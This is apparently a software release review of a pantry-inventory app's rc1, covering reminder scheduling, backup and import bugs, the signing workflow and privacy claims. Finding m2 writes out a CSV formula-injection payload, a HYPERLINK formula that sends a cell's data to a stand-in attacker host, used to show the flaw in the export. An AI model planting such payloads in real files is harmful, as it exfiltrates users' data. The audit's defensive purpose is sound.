# Final review of release candidate rc1 (T29)

- **Reviewed:** branch `release/rc1` at `f513c15`, 25 Nov 2026.
- **Scope:** `docs/architecture.md` §19 T29: data durability and migrations, notification scheduling, import and merge, release and signing, privacy claims against actual network traffic.
- **Method:** independent reading of the code, plus throwaway tests and scripts where a suspicion could be proved. No application code was changed.

## Summary

| Severity | Count | Meaning |
|---|---|---|
| Blocker | 2 | Must fix before any release |
| Major | 4 | Should fix before release |
| Minor | 13 | Fix soon; none stops the release alone |
| Note | 12 | For the owner's information |

The two blockers are small to fix:

1. **B1:** on Android 12 and later, every reminder scheduling call sends the user to the system "Alarms & reminders" screen. One line fixes it.
2. **B2:** the public privacy policy still carries a visible "Draft" banner. The owner has to review and sign it off.

No finding lets a user lose their inventory in normal use of rc1. Three of the Majors weaken a promise the app makes: M2 (stock comes back after an import), M3 (backups become unreadable once products can be deleted) and M4 (Delete all data can leave the data on disk).

## What was run

| Check | Result |
|---|---|
| `npm ci`, `npm run lint`, `npm run typecheck`, `npm test` in `app/` | All green: 1660 tests passed, 2 skipped |
| `npm run build` in `app/` | Green. Every URL in `dist/` was listed and classified (see P-checks under "Verified OK") |
| Playwright `smoke.spec.ts` and `scan.spec.ts` against the production build, with the system Chrome | 8 passed, including "never talks to another host" |
| Throwaway Vitest files (three, in `app/tests/unit/_t29/`, removed afterwards) | Results quoted in each finding as "Reproduced" |
| One `curl -D -` to the Open Food Facts v3.6 product endpoint, with a generic User-Agent | No `Set-Cookie` header in the response |

Not run:

- **The full Playwright suite.** The Playwright browser download is blocked in this environment, so only the two specs above ran, on the system Chrome.
- **Any device test.** Every device row in `docs/release/test-matrix.md` is still "not yet run".
- **A Gradle build.** No Android SDK here. The Android findings come from reading the plugin sources in `node_modules`.

---

## Blocker

### B1. Android 12+: scheduling a reminder opens the system "Alarms & reminders" screen

- **Area:** notifications (§10.3.6).
- **Where:** `app/src/services/notifications/backend.native.ts:65-78`.
- **What is wrong:** the app schedules with `schedule: { at, allowWhileIdle: true }` and nothing else. The pinned plugin, `@capacitor/local-notifications` 8.3.1, added `isExactNotification` in 8.3.0, and it **defaults to `true`**. On API 31+, when the app may not schedule exact alarms, `schedule()` starts `ACTION_REQUEST_SCHEDULE_EXACT_ALARM` before it schedules anything. The app removes `SCHEDULE_EXACT_ALARM` from its manifest on purpose, so `canScheduleExactAlarms()` is false for it, and the branch is taken on every `schedule()` call.
- **Why it matters:** the user is thrown out of the app to a system screen about two seconds after saving a dated item, after turning reminders on, and whenever the plan changes. The permission shown there is one the app does not declare, so the user cannot grant it. This contradicts §10.3.6 rule 1 and test-matrix row N15 ("No exact-alarm permission is requested"). The de-Googled phones the app targets all run Android 12 or later.
- **How confirmed:** code reading of the installed plugin. Not run on a device.
  - `node_modules/@capacitor/local-notifications/android/.../LocalNotificationsPlugin.kt:104-134`: `honorExact = notifications.any { it.isExactNotification }`, then `startActivityForResult(… ACTION_REQUEST_SCHEDULE_EXACT_ALARM …)`.
  - `.../LocalNotification.kt:43,185`: the default is `true`.
  - `dist/esm/definitions.d.ts:881-896`: "Defaults to `true`: on `schedule()` (API 31+), if the app isn't yet allowed to schedule exact alarms the system "Alarms & reminders" settings screen is opened … Set to `false` to schedule this notification as inexact outright."
  - The comment at the top of `backend.native.ts` describes the behaviour of the older plugin.
- **Suggested fix:**
  1. Add `isExactNotification: false` to every notification in `backend.native.ts`.
  2. Add a unit test on the mapped payload.
  3. Run rows N5, N13 and N15 of the test matrix on an Android 12+ device before release.
  4. Correct the file's header comment.

### B2. The public privacy policy is still marked "Draft"

- **Area:** privacy claims (§15.3); release gate, owner action.
- **Where:** `site/src/views/Privacy.astro:17`; `site/src/i18n/en.ts:415`; `site/src/i18n/pt.ts:415`.
- **What is wrong:** `/privacy` and `/pt/privacy` render an amber notice: "Draft: this policy must be reviewed by the project owner before launch."
- **Why it matters:** this URL is the Privacy Policy URL given to App Store Connect (`docs/release/app-privacy-answers.md` §1) and is linked from the app and from Zapstore. Shipping with a policy that says it has not been reviewed is a release stopper.
- **How confirmed:** code reading.
- **Suggested fix:** the owner reviews the text, the wording gaps in m13 are corrected in the same edit, and then the `draft` line and its strings are removed. Add a line to `docs/release/app-store.md` so that this step is checked before submission.

---

## Major

### M1. Pending reminders are not moved when the device changes time zone

- **Area:** notifications (§5.2 rule 6, §10.3.1).
- **Where:** `app/src/services/notifications/scheduler.ts:104-105` (`hashOf`) and `:241-250` (the `changed` filter).
- **What is wrong:** a notification is scheduled at an absolute instant, computed from `fireAtLocal` in the zone the device was in at that moment. The reconcile reschedules an item only if its text, `fireAtLocal` string, route or id changed. After a zone change none of those change, so the resume reconcile leaves every pending notification where it was.
- **Why it matters:** §5.2 says reminders "follow the device zone", and §10.3.1 says no notification is ever scheduled for another time of day. A user who moves from Lisbon to New York gets the 09:00 reminders at 04:00, until something else happens to change each reminder.
- **How confirmed:** reproduced with the real `deviceLocalTime` and the fake backend.
  - `TZ=Europe/Lisbon`, reconcile: `exp:2027-03-31:30` is scheduled at `2027-03-01T09:00:00Z`.
  - `TZ=America/New_York`, `reconcile('resume')`: no `schedule` call; the item stays at `09:00Z`. The wanted instant is `14:00Z`.
- **Suggested fix:** include `item.at.getTime()` (or the zone offset) in `contentHash`, and add a test that changes the zone between two reconciles.

Daylight saving on its own is handled correctly: see "Verified OK".

### M2. "Keep newest" brings back a batch that was used up after the backup was made

- **Area:** import and merge (§10.5.3, I3 and I5).
- **Where:** `app/src/domain/importMerge.ts:243-265` (only live local batches are match candidates) and `:412-421` ("Imported live batch with no local match: inserted under both rules").
- **What is wrong:** a local batch that is now a tombstone (used, donated, discarded) is invisible to the matcher. The same batch, live in an older file, is treated as new and inserted. The local deletion is newer than the imported row, but that is never compared.
- **Why it matters:** the default rule tells the user that the newest side wins. Stock the household no longer has comes back, so the dashboard shows more days of cover than exist. For this app, over-counting is the dangerous direction. The preview does list the product as a quantity conflict, but nothing says that used-up stock will return.
- **How confirmed:** reproduced. Export; three days later `removeBatch(batch, 'use')`; import the export with Keep newest. The batch is live again with its old quantity (file `updatedAt` 2026-09-12, local tombstone 2026-11-27).
- **Suggested fix:**
  1. In `classify`, also look up local tombstoned batches by id.
  2. Under Keep newest, skip the insert when the local `deletedAt` is later than the imported `updatedAt`.
  3. Under Keep both, insert as now.
  4. Decide the same question for whole products (see m7) and say so in the spec's I5 table, which is silent on this case.

### M3. A deleted product that shares its barcode with a live one makes every snapshot and export unreadable (latent in rc1)

- **Area:** data durability, restore, import (§10.4 rule 6, §10.5.4).
- **Where:** `app/src/services/backup/validateFile.ts:97-102`; `app/src/domain/validation.ts:163`.
- **What is wrong:** the file validator runs the "barcode unique among live products" rule for **every** product row, tombstones included. The write path runs it for live rows only (`app/src/data/write.ts`, `validateInTx`). So the database may legally hold a tombstoned product and a live product with the same barcode, and the validator then rejects the whole file.
- **Why it matters:** once that state exists:
  - `findRestorable()` returns null for `latest.json` and for every daily file, so no restore is offered after the WebView storage is evicted or after a phone transfer;
  - every JSON export the user makes is rejected on import as "invalid at row N".

  That is silent, total loss of the backups. In rc1 the state cannot be reached from the UI, because no screen deletes a product. But `productsRepository.remove` exists and is tested, and "delete an item, later scan it again" is the first thing users will do once a delete button ships.
- **How confirmed:** reproduced. `productsRepository.remove(p)`, then `addStock` with the same barcode:
  - `parseBackupFile` → `invalid: row 3 of products: Invalid barcode: unique among live products`;
  - `parseJsonBackup` → `invalid`;
  - after emptying the database, `backup.findRestorable()` → `null`, with `latest.json` and the daily file present.
- **Suggested fix:**
  1. In `validateFile.ts`, pass `others` only when the row is live (as `write.ts` does).
  2. Add a test that deletes and re-adds a barcode and then round-trips the snapshot.
  3. More generally, add a property test: after any sequence of operations, the snapshot and the export must validate.

### M4. "Delete all data" can leave the inventory on disk, and reports success

- **Area:** data durability and privacy (§10.4 rule 7, §15.3 item 9, E19).
- **Where:** `app/src/ui/pages/settings/DeleteAllData.tsx:42-51`; `app/src/services/backup/files.native.ts:38`; `app/src/services/backup/snapshot.ts:200-204`; `app/src/services/runtime.ts:215`.
- **What is wrong:** four separate problems.
  1. **Order.** The database is cleared first, the snapshot files second. If the app is killed in between, or `readdir` throws, the next start finds an empty database and a full snapshot, and the Restore screen offers the "deleted" inventory. "Start fresh" then keeps the old daily files for up to seven more days of use.
  2. **Silent failure.** `files.native.ts` swallows every `deleteFile` error, so a file that could not be removed still counts as a successful wipe.
  3. **A write already in flight.** `backup.stop()` does not remove the `platform.onResume(() => backup.flush())` listener registered in `runtime.ts`, and `removeAll()` does not wait for the write chain. A flush that started before the wipe finishes after it and writes `latest.json` again with the old data.
  4. **Leftovers.** The share cache (`Directory.Cache/share/`, the last exported backup or PDF) is emptied only at the next cold start (`platform.native.ts:125`). Notifications already delivered stay in the notification tray with product names; only pending ones are cancelled.
- **Why it matters:** the privacy policy and §15.3 promise that "Delete all data" removes everything. On iPhone the snapshot folder is also part of the user's iCloud backup.
- **How confirmed:** reproduced for problems 1 and 3 with the fake files. Problems 2 and 4 by code reading.
  - Problem 1: after `stop(); whenIdle(); deleteAllData()` without the removal, `findRestorable()` returns `latest.json` with 20 products.
  - Problem 3: with a slow `writeAtomic`, a `flush()` issued after `stop()` leaves `latest.json` on disk after `deleteAllData()` and `removeAll()`.
- **Suggested fix:**
  1. Run the whole wipe inside `backup.suspendWhile(...)`, so no write can start and a running one finishes first.
  2. Remove the snapshot files first, list the folder again and fail the wipe if anything is left. Only then clear the database.
  3. Let `remove` ignore only "file does not exist".
  4. Empty the share cache and call `removeAllDeliveredNotifications()` as part of the wipe.

---

## Minor

### m1. The import schema lets unknown keys through when they are named like `Object.prototype` members

- **Area:** import (§10.5.4).
- **Where:** `app/src/services/exportImport/jsonSchema.ts:103`.
- **What is wrong:** `s.properties?.[key]` finds inherited members, so keys such as `constructor`, `toString`, `hasOwnProperty` and `__proto__` are treated as known properties with an empty schema. `additionalProperties: false` never fires for them.
- **Why it matters:** arbitrary extra data gets into stored rows and into later exports. There is no prototype pollution: `JSON.parse` makes them own properties, and the code copies rows with spread.
- **How confirmed:** reproduced. A product row with those four keys passes `parseJsonBackup`, while a key named `evilExtra` is rejected. After a restore-mode import the keys are in IndexedDB. `({}).polluted` stays undefined.
- **Suggested fix:** use `Object.hasOwn(s.properties ?? {}, key)`, and the same for `required`. Build the schema's `properties` with a null prototype.

### m2. Ids are free text, and id columns are not guarded in the CSV export

- **Area:** import, CSV (§10.5.2).
- **Where:** `app/src/services/exportImport/schema.ts:85` (`Id: text(64)`); `app/src/services/exportImport/csvInventory.ts:45` (`TEXT_COLUMNS`); `app/src/services/exportImport/csv.ts:9`.
- **What is wrong:**
  - A JSON import accepts any string of up to 64 characters as an id.
  - The CSV writer guards only six text columns, so `product_id` and `batch_id` are written raw.
  - The guard does not cover cells that start with a tab or a carriage return. Restore mode stores names without trimming, so such a cell can exist.
  - Ids also go into routes (`inventoryItemPath(productId)`), where `/`, `?` or `#` are not expected.
- **Why it matters:** importing a crafted backup and later opening the CSV export in a spreadsheet runs a formula.
- **How confirmed:** reproduced. An imported product with id `=HYPERLINK("http://evil.example/?"&A2,"x")` and batch id `@SUM(1+1)` appears unguarded in the exported CSV line.
- **Suggested fix:** restrict `Id` in the schema to `^[A-Za-z0-9_-]{1,64}$` (the CSV reader already uses that pattern), guard every non-numeric cell, and add `\t` and `\r` to the trigger set.

### m3. Restore accepts files that break invariants the write path enforces

- **Area:** import in restore mode, and snapshot restore (§10.5.4).
- **Where:** `app/src/services/backup/validateFile.ts:57-83`; `app/src/data/dump.ts:38-57` (`replaceAll` stores rows as given).
- **What is wrong:** each of these is accepted:
  - a live batch of a tombstoned product, or in a tombstoned location;
  - two live batches on one merge key;
  - a dangling `usualLocationId` or `settings.lastUsedLocationId`;
  - two kit reviews in progress;
  - duplicate live location names;
  - `filledOn` in the future;
  - a stock event that points at nothing.
- **Why it matters:** only a hand-edited or damaged file gets here, but afterwards edits fail validation ("Could not save") or Undo is refused, with no way to repair it in the app.
- **How confirmed:** reproduced: nine crafted files, all accepted by `preview` on an empty device. A settings value outside its range was correctly rejected.
- **Suggested fix:** add the cross-row checks to `validateData`. For references that can be repaired safely (usual place, last used location), null them instead of rejecting.

### m4. After "Keep both", Undo is refused for that product from then on

- **Area:** import, undo.
- **Where:** `app/src/data/operations/stock.ts:226-240`.
- **What is wrong:** Keep both deliberately creates two live batches with the same merge key. Undo then checks every pair of the product's live batches, including pairs it did not touch, and returns `changed`.
- **Why it matters:** every later Undo on that product shows "Could not undo. The item changed."
- **How confirmed:** reproduced. Keep both, then `useStock(product, 1)`, then `undo` → `{ ok: false, reason: 'changed' }`.
- **Suggested fix:** compare only pairs where at least one batch is restored by this undo. Or offer a "merge duplicates" action after a Keep both import.

### m5. Undo decides "changed" by comparing timestamps

- **Area:** undo (§4.8).
- **Where:** `app/src/data/operations/stock.ts:218`.
- **What is wrong:** an event's `updatedAt` can be a few milliseconds later than its batch's. If the clock steps backwards before the next write, that write gets `previous + 1 ms`, which is still not later than the event, so the first action can be undone over the second.
- **Why it matters:** a later change is silently erased. It needs a backward clock step and a second write while the first Undo is still on offer, so it is rare.
- **How confirmed:** reproduced with a clock that advances 2 ms per read and then steps back 30 s. Two uses, the first undone: stock 20 → 20 instead of 19, with `{ ok: true }`.
- **Suggested fix:** store the batch's `updatedAt` as written in the event (`batchUpdatedAt`) and require equality.

### m6. A large import freezes the UI

- **Area:** import (I1).
- **Where:** `app/src/services/backup/validateFile.ts:101` (every product is checked against all products); `app/src/domain/importMerge.ts:226` (batches are filtered per product).
- **What is wrong:** validation and classification are quadratic and run on the main thread.
- **Why it matters:** the 20 MB limit allows files that block a phone for a minute or more.
- **How confirmed:** measured. A 10.9 MB file with 15,000 products: 3.6 s to validate and 5.5 s for `preview` in Node on a desktop CPU.
- **Suggested fix:** index barcodes and batches in maps once; lower the limit, or run the preview in a worker.

A file nested 200,000 levels deep throws a `RangeError` in `stripControlCharacters`. The page catches it and shows "invalid", which is acceptable.

### m7. Product tombstones are ignored by the merge

- **Area:** import (I5, last row of the table).
- **Where:** `app/src/domain/importMerge.ts:219`.
- **What is wrong:** an imported tombstoned product is skipped entirely, so a product deleted on the other device is never deleted here. In the other direction, a product deleted locally after the backup comes back as "New".
- **Why it matters:** it deviates from the I5 table. The direction is the safe one (nothing is deleted), and the preview names the product.
- **How confirmed:** code reading. The re-add case was reproduced: the preview lists the deleted product under "New".
- **Suggested fix:** decide together with M2 and write the rule into §10.5.3.

### m8. "Start fresh" is one tap and leaves no way back

- **Area:** restore (§10.4 rule 6).
- **Where:** `app/src/App.tsx:113`.
- **What is wrong:** there is no confirmation. Once onboarding is completed, the first snapshot overwrites `latest.json` and today's daily file. Older daily files remain for a while, but no screen can restore them, because `findRestorable` only runs on an empty database.
- **Why it matters:** one wrong tap after an eviction, and the inventory is out of reach.
- **How confirmed:** code reading. This follows the spec as written.
- **Suggested fix:** confirm "Start fresh", or keep the old `latest.json` as `before-fresh.json` and offer "Restore the safety copy from <date>" on Export & import while such a file exists.

### m9. Workflow actions are pinned to tags

- **Area:** release.
- **Where:** `.github/workflows/android-release.yml:52,71,77,251,266`; `.github/workflows/app-ci.yml`.
- **What is wrong:** `actions/checkout@v4`, `setup-node@v4`, `setup-java@v4`, `upload-artifact@v4` and `download-artifact@v4` are mutable tags.
- **Why it matters:** the release job handles the signing keystore. All five are GitHub's own actions, which limits the risk.
- **How confirmed:** code reading.
- **Suggested fix:** pin each to a full commit SHA with the version in a comment.

### m10. The signing key is available to more runs than a release

- **Area:** release.
- **Where:** `.github/workflows/android-release.yml:20-29,134-172,250-256`.
- **What is wrong:**
  - A dry run on any branch signs the APK with the release key and uploads it as a workflow artifact for seven days. On a public repository, any signed-in GitHub user can download it.
  - A real release is not required to be built from a commit on `main`, and the release job runs no tests.
  - The signature check accepts any single signer; it does not compare the certificate with the expected one.
- **Why it matters:**
  - A release-signed build of unreviewed code can circulate.
  - A release signed with the wrong keystore cannot be installed over the previous version. Users would have to uninstall, which deletes their data.
- **How confirmed:** code reading.
- **Suggested fix:**
  1. Build dry runs unsigned unless a second input asks for signing.
  2. Move the four secrets to a GitHub Environment restricted to `v*` tags, with the owner as required reviewer.
  3. Check that the tag commit is an ancestor of `origin/main` and that `app-ci` passed for it.
  4. Commit the expected certificate SHA-256 (a public value) and fail if the APK's differs.

### m11. `zapstore.yaml` and the option B instructions

- **Area:** release.
- **Where:** `zapstore.yaml:11`; `.github/workflows/android-release.yml:222-232`; `docs/release/zapstore.md` steps 3 and 12.
- **What is wrong:**
  - `match: 'myprepstock-.*\.apk$'` also matches `myprepstock-X.Y.Z-unsigned.apk`.
  - In option B the release notes keep the "Unsigned build" banner and the checksum of the unsigned file after the owner uploads the signed one. The doc does not say to edit them.
  - Step 3 refers to "step 9b", which does not exist (it is step 12).
- **Why it matters:** if the unsigned asset is not deleted, Zapstore sees two matching APKs. A published release would say it is unsigned.
- **How confirmed:** code reading against `docs/plan/research-2026-11.md` §1. The other fields in `zapstore.yaml` match that note, and every icon and image path exists.
- **Suggested fix:** use `match: '^myprepstock-[0-9]+\.[0-9]+\.[0-9]+\.apk$'`, add "edit the release notes" to step 12, and fix the step reference.

### m12. The no-Google check has gaps in its group list

- **Area:** release.
- **Where:** `app/scripts/check-android-deps.mjs:21-26`.
- **What is wrong:** the check runs on `releaseRuntimeClasspath` and the merged release manifest, in the release job, which is right. The list omits `com.google.android.play` (Play Core, review, integrity), `com.android.installreferrer`, `com.google.android.datatransport` and `com.google.android.odml`. Local `.jar` and `.aar` files (`fileTree('libs')`, `flatDir`) do not appear in the dependency report at all.
- **Why it matters:** a plugin could bring one of these in without failing CI.
- **How confirmed:** code reading. `app/android/app/libs` does not exist today.
- **Suggested fix:** add the four groups, and fail if `app/android/app/libs` or the Cordova `libs` folder contains any file.

### m13. Privacy wording does not match the traffic exactly

- **Area:** privacy claims (§15).
- **Where:** `site/src/i18n/en.ts:455-456,470` (and `pt.ts`); `docs/release/app-store-metadata/review-notes.txt:18`; `docs/release/app-store-metadata/en/description.txt:28`; `docs/architecture.md` §15.1.
- **What is wrong:** the only outbound host is Open Food Facts, and only while the lookup is on. That part holds. Three details differ:
  1. **More than the barcode is sent.** The request also carries `lc=<app language>` and the field list (`app/src/services/off/config.ts:76`), plus whatever the HTTP stack adds: on the web app the browser's own User-Agent, `Accept-Language` and `Origin`. The texts say "only the barcode number and the app's name and version" and "nothing about you".
  2. **The same barcode can be sent again.** "Not found" answers are retried after 30 days, and a found entry older than 180 days is refreshed once (`app/src/services/off/client.ts:169-174`). The policy says "the same product is not looked up twice"; the site says "only when you scan a new barcode".
  3. **The web app's hosting is not mentioned.** §15.3 item 8 requires the policy to say that Vercel receives request data when the web app's files load. The policy's "This website" section names `myprepstock.com` only, and the app section says the lookup "is the only network request the app makes".
- **Why it matters:** each is a small gap between a written promise and the code.
- **How confirmed:** code reading, plus the URL inventory of `dist/`.
- **Suggested fix:** in the same edit as B2:
  - say "the barcode, the app's language, name and version, and the usual technical data of a web request";
  - say "not looked up again for months" (or drop the refresh);
  - add a sentence on `app.myprepstock.com` hosting.

---

## Notes

- **n1. Snapshot rename on iOS.** `writeAtomic` writes `<name>.tmp` and renames it. Whether the native rename replaces the target in one step could not be checked: the library that does it (`IONFilesystemLib` 2.0.1) is not in `node_modules`. The code already copes with the bad case, because `findRestorable` tries `latest.json.tmp` when `latest.json` is missing or invalid. Add a kill-during-write check to the device matrix.
- **n2. Pre-upgrade copies cannot be restored from the app.** `pre-upgrade-v<n>.json` is written before an upgrade, but `findRestorable` never looks at it and the folder is not visible to the user. Before schema version 2 ships, add a way to restore it. The copy can also be older than the database by up to the last unflushed minute, since nothing can flush before the database opens.
- **n3. "Fill date not in the future" is checked on every write of a live batch** (`app/src/domain/validation.ts:189`). After travelling west across midnight, or with a wrong clock, every action on a container filled "today" fails until the date catches up.
- **n4. Transaction durability.** Dexie uses the browser default, which on Chromium (Android WebView) is relaxed: a commit can be lost on power failure, not on an app kill. `chromeTransactionDurability: 'strict'` is available if wanted.
- **n5. Scheduler details.**
  - An overdue kit review gets no further system notification: only future fire times are planned.
  - A dismissal made between the scheduler's read and its `replaceAll` is lost.
  - A reconcile already running when Delete all data starts can schedule once more; the reconcile that follows two seconds later cancels it.
- **n6. Languages in the release build.** `android-release.yml` and `app/vercel.json` do not set `VITE_LANGS`, so the build offers English and Portuguese only. That matches the store metadata, `zapstore.yaml` and `CFBundleLocalizations`. If the ten translated languages are meant to ship, all four places change together.
- **n7. Test coverage against §19 T28.** `playwright.config.ts` has Chromium projects only, and CI installs Chromium only; the contract says Chromium and WebKit. Every device row of the test matrix is "not yet run".
- **n8. "Data Not Collected".** The reasoning in `app-privacy-answers.md` is defensible, since Open Food Facts is not an SDK or a partner. It is still a judgement the owner makes. On iOS the native HTTP stack keeps cookies by default; Open Food Facts sets none today (one request checked), so the "no cookie" statement holds only as long as that stays true.
- **n9. Version numbers.** `package.json` is `0.1.0` (versionCode 100), and the tag must match it. iOS uses the same number as its build number, so a second upload of the same version needs a patch bump.
- **n10. Secrets and the build.** The keystore passwords are environment variables of the whole Gradle build, so every Gradle plugin can read them. Nothing prints them. Signing with `apksigner` in a separate step after an unsigned build would keep them away from build code. The release job also restores npm and Gradle caches; a release build is safer without caches.
- **n11. `needsDetails` is validated strictly on import.** It is a derived flag. If a later version changes the rule, older backups will be rejected. Recompute it on import instead.
- **n12. Daily files and a wrong clock.** A device clock set far in the future creates `daily-<future>.json` files that sort newest and push real ones out. `latest.json` is unaffected.

---

## Verified OK

### Data durability and migrations

- **Single write path.** Every synced write goes through `write()` in one transaction with exactly one change-log entry. `updatedAt` strictly increases per row, also with a clock that goes backwards.
- **Empty-database guard.** `writeSnapshot` never writes when onboarding is not completed and there is no live product.
- **Snapshot consistency.** The file and the change-log `seq` it covers are read in one transaction; a write that lands during a snapshot triggers the next one.
- **Debounce and triggers.** 5 s debounce, 60 s ceiling, flush on pause, daily copy on start and on resume; writes are serialised on one chain.
- **Retention.** Seven daily files and two pre-upgrade files are kept.
- **Restore detection.** Runs only on an empty database; tries `latest.json`, its `.tmp`, then daily files newest first; skips files that do not parse or validate; keeps this device's `deviceId`; holds snapshot writes during the restore.
- **Snapshot of real use.** A snapshot and an export taken after the operations the UI offers validate. Covered: add, merge, use, undo, refill with split, edit with move, snooze, donate, category and location delete and re-create, pet add and remove, kit review, settings change.
- **Open guards.** A database from a newer version is detected before Dexie opens it (E13). A failed upgrade leaves the data and offers the recovery export (E12). No IndexedDB gives E15.
- **Delete all data, other than M4.** The two-step confirmation exists; all 14 stores are cleared and re-seeded in one transaction with a new device id. `localStorage` holds only the appearance and language mirrors.
- **Persistent storage.** `navigator.storage.persist()` is requested once onboarding completes.
- **Android backup rules.** Cloud backup excludes every domain; device-to-device transfer includes only `files/snapshots/`; backup is off below API 29.

### Notifications

- **Budget.** 200 distinct expiry dates give exactly 60 pending notifications, with the kit review among them. A second reconcile schedules nothing.
- **Ids.** `exp:2027-03-31:30` → 1228675351 as specified. Stored ids are kept, and collisions resolve to the next free id.
- **Reconcile.** Stale ids are cancelled; missing or changed items are scheduled; a failed `schedule` is not recorded as scheduled and is retried.
- **Daylight saving, Europe/Lisbon.** 09:00 on 27 Mar 2027 is 09:00 UTC, and 09:00 on 28 Mar 2027 (the transition day) is 08:00 UTC. A time inside the skipped hour moves forward; an ambiguous time takes the first occurrence.
- **Permission denied or switched off.** Everything pending is cancelled and the rows become in-app reminders.
- **Delete all data.** `cancelAll` leaves nothing pending, and the next reconcile schedules nothing (reminders default to off after the re-seed).
- **Android.** The manifest removes both exact-alarm permissions, and CI checks the merged manifest. No Play Services or FCM. `RECEIVE_BOOT_COMPLETED` is declared for the plugin's restore after boot.

### Import and merge

- **Nothing is written by a preview.** The plan is rebuilt from current data at apply time and applied in one transaction with snapshot writes held back.
- **Rejections.** Files over 20 MB are rejected before they are read. Wrong format, newer `formatVersion` or `schemaVersion`, a bad row, a dangling batch reference and duplicate ids are each rejected as a whole file.
- **Restore mode and merge mode.** The choice follows I2; household and settings are replaced only on an empty device.
- **Id collisions.** A new batch never takes the id of a live local batch. Keep both uses new ids.
- **Barcodes.** A barcode held by another live product is not taken over.
- **Prototype pollution.** None found: rows are copied with spread, and lookups keyed by file values use `Map`.
- **CSV.** The six text columns are guarded on export and unguarded again on import.

### Release and signing

- **No route from a fork to the secrets.** `app-ci` uses `pull_request` (not `pull_request_target`) with `contents: read` and no secrets. `android-release` runs only on `v*.*.*` tags and manual dispatch.
- **Secret handling.** Secrets are passed per step. The keystore is written with `umask 077` to the runner's temp folder and removed in an `always()` step. Only certificate digests are printed. `.gitignore` excludes keystores and `.env`.
- **Permissions.** Only the separate release job has `contents: write`.
- **Unsigned path.** Some-but-not-all secrets fail the build. No secrets gives an `-unsigned.apk` and a draft release.
- **Single APK and signer.** Exactly one APK is required, and exactly one signer.
- **No-Google check.** Runs on the release classpath and the merged release manifest in the release job. CI also has a negative test that injects Play Services.
- **Billing plugin.** `cordova-plugin-purchase` is included for iOS only.
- **Version logic.** `versionCode = major × 10000 + minor × 100 + patch`; minor and patch are capped at 99; code 0 is refused. The tag must equal the package version and be above every earlier tag; the native projects are checked in CI.
- **iOS project.** Automatic signing; bundle id `com.myprepstock.app`; `ITSAppUsesNonExemptEncryption` false; a camera usage string; no file sharing key. `PrivacyInfo.xcprivacy` declares no tracking, no collected data and the file-timestamp API; the app's own Swift code uses no `UserDefaults`.
- **Docs.** `docs/release/zapstore.md` section B matches the workflow step by step, apart from m11.

### Privacy and network

- **Network calls in the source.** Two only: the Open Food Facts client (`fetch` on the web, `CapacitorHttp.get` on native) and a same-origin `fetch` of language files. No `XMLHttpRequest`, `WebSocket`, `EventSource` or `sendBeacon`.
- **Lookup gate.** Every network lookup passes one function that checks `lookupEnabled` and the online state first. Turning the switch off clears the queue.
- **Built `dist/`.**
  - The only request host is `world.openfoodfacts.org`.
  - The staging host is absent.
  - The other URLs are links, licence texts, XML namespaces and library error messages.
  - The `fastly.jsdelivr.net` string is the zxing library's default, overridden to the bundled `.wasm` before the first detector exists. The CSP would block it in any case.
  - No remote fonts, images or styles.
- **CSP.** The meta tag in `index.html` and the header in `app/vercel.json` are identical to §15.2 (the header adds `frame-ancestors`).
- **User-Agent.** `MyPrepstock/<version> (hello@myprepstock.com)`: a generic contact address.
- **Site.** Loads nothing from third parties, and its CSP allows only its own origin.
- **Tips.** No receipt validation server is configured.
